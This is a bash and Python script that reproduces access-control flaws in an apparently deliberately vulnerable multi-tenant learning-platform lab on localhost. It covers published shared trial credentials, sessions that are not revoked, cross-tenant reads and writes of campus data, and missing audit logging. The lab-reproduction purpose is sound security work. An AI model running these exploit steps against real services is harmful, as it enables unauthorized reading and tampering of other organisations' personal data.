#!/usr/bin/env bash
# main（脆弱な構成）で、公表された構造上の要因を教材として再現する。
# 127.0.0.1 の自分のラボ以外には絶対に実行しないこと。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-21380}"
BASE_URL="http://127.0.0.1:${PORT}"

TMP_DIR="$(mktemp -d)"
trap 'rm -rf "$TMP_DIR"' EXIT

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 30); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if echo "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-tenant-lms-lab" and d.get("campuses_seeded")==4 else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-tenant-lms-lab did not become ready on ${BASE_URL} (another service on this port?)" >&2
  exit 1
fi

pre_logs="$(docker compose exec -T db psql -U postgres -d lms_portal -t -A -c "SELECT count(*) FROM access_audit_logs;")"
if ! [[ "$pre_logs" =~ ^[0-9]+$ ]]; then
  echo "FAIL: could not read access_audit_logs count (got '${pre_logs}')" >&2
  exit 1
fi

python3 - "$BASE_URL" <<'PY'
import json, re, sys, urllib.error, urllib.request

BASE = sys.argv[1]

def req(method, path, token=None, body=None):
    data = None if body is None else json.dumps(body).encode("utf-8")
    r = urllib.request.Request(BASE + path, data=data, method=method)
    if body is not None:
        r.add_header("Content-Type", "application/json")
    if token:
        r.add_header("Authorization", f"Bearer {token}")
    try:
        with urllib.request.urlopen(r, timeout=5) as resp:
            return resp.status, resp.read().decode("utf-8")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8")

def fail(msg):
    print(f"FAIL: {msg}", file=sys.stderr)
    sys.exit(1)

print("=== [1] Shared trial account: published credentials, login, stale session, ineffective logout ===")
st, page = req("GET", "/trial")
m_id = re.search(r"<dt>ログインID</dt><dd>([^<]+)</dd>", page)
m_pw = re.search(r"<dt>パスワード</dt><dd>([^<]+)</dd>", page)
if st != 200 or not m_id or not m_pw:
    fail(f"expected /trial to publish shared trial credentials (status={st})")
trial_id, trial_pw = m_id.group(1), m_pw.group(1)
st, body = req("POST", "/api/login", body={"email": trial_id, "password": trial_pw})
if st != 200:
    fail(f"expected login with published trial credentials to succeed, got {st}")
trial_token = json.loads(body)["token"]
st, body = req("GET", "/api/me", trial_token)
if st != 200 or json.loads(body).get("campus_id") != 900:
    fail(f"expected trial account to belong to trial tenant 900, got {st} {body}")
st, body = req("GET", "/api/me", "sess-trial-preexisting-0001")
if st != 200:
    fail(f"expected pre-existing trial session to be accepted, got {st}")
st, _ = req("POST", "/api/logout", trial_token)
st2, _ = req("GET", "/api/me", trial_token)
if st != 200 or st2 != 200:
    fail(f"expected logout to leave the session usable on vulnerable main (logout={st}, me_after={st2})")
print(f"REPRODUCED [1]: /trial publishes '{trial_id}', login works (tenant 900), stale session accepted, logout does not revoke.")

print("=== [2] Cross-tenant read by calling the API directly (not via the screen) ===")
leaked = {}
for cid, want_rep, want_teacher in ((101, "高橋 誠", "山田 太郎"), (102, "田中 優子", "鈴木 一郎"), (103, "小林 剛", "渡辺 健太")):
    st_p, prof = req("GET", f"/api/campuses/{cid}", trial_token)
    st_t, tch = req("GET", f"/api/campuses/{cid}/teachers", trial_token)
    if st_p != 200 or json.loads(prof).get("representative_name") != want_rep:
        fail(f"expected cross-tenant profile read of campus {cid} to succeed, got {st_p}")
    names = [t["full_name"] for t in json.loads(tch).get("teachers", [])] if st_t == 200 else []
    if want_teacher not in names:
        fail(f"expected cross-tenant teacher list of campus {cid} to leak, got {st_t}")
    leaked[cid] = (json.loads(prof)["phone"], len(names))
print(f"REPRODUCED [2]: tenant-900 trial account read representative/phone and teacher lists of campuses {sorted(leaked)}: {leaked}")

print("=== [3] Cross-tenant write (tampering) and restore ===")
st, body = req("PUT", "/api/campuses/102", trial_token, {"representative_name": "改ざん 試験"})
if st != 200 or json.loads(body).get("representative_name") != "改ざん 試験":
    fail(f"expected cross-tenant update of campus 102 to succeed, got {st} {body}")
st, body = req("PUT", "/api/campuses/102", trial_token, {"representative_name": "田中 優子"})
if st != 200 or json.loads(body).get("representative_name") != "田中 優子":
    fail(f"failed to restore campus 102 representative ({st})")
print("REPRODUCED [3]: trial account rewrote campus 102 representative (restored afterwards).")
PY

post_logs="$(docker compose exec -T db psql -U postgres -d lms_portal -t -A -c "SELECT count(*) FROM access_audit_logs;")"
echo "=== [4] Audit trail ==="
if [[ "${post_logs}" != "${pre_logs}" ]]; then
  echo "FAIL: expected 0 new audit rows on vulnerable main (pre=${pre_logs}, post=${post_logs})" >&2
  exit 1
fi
echo "REPRODUCED [4]: cross-tenant reads/writes left 0 new rows in access_audit_logs (pre=${pre_logs}, post=${post_logs})."
echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
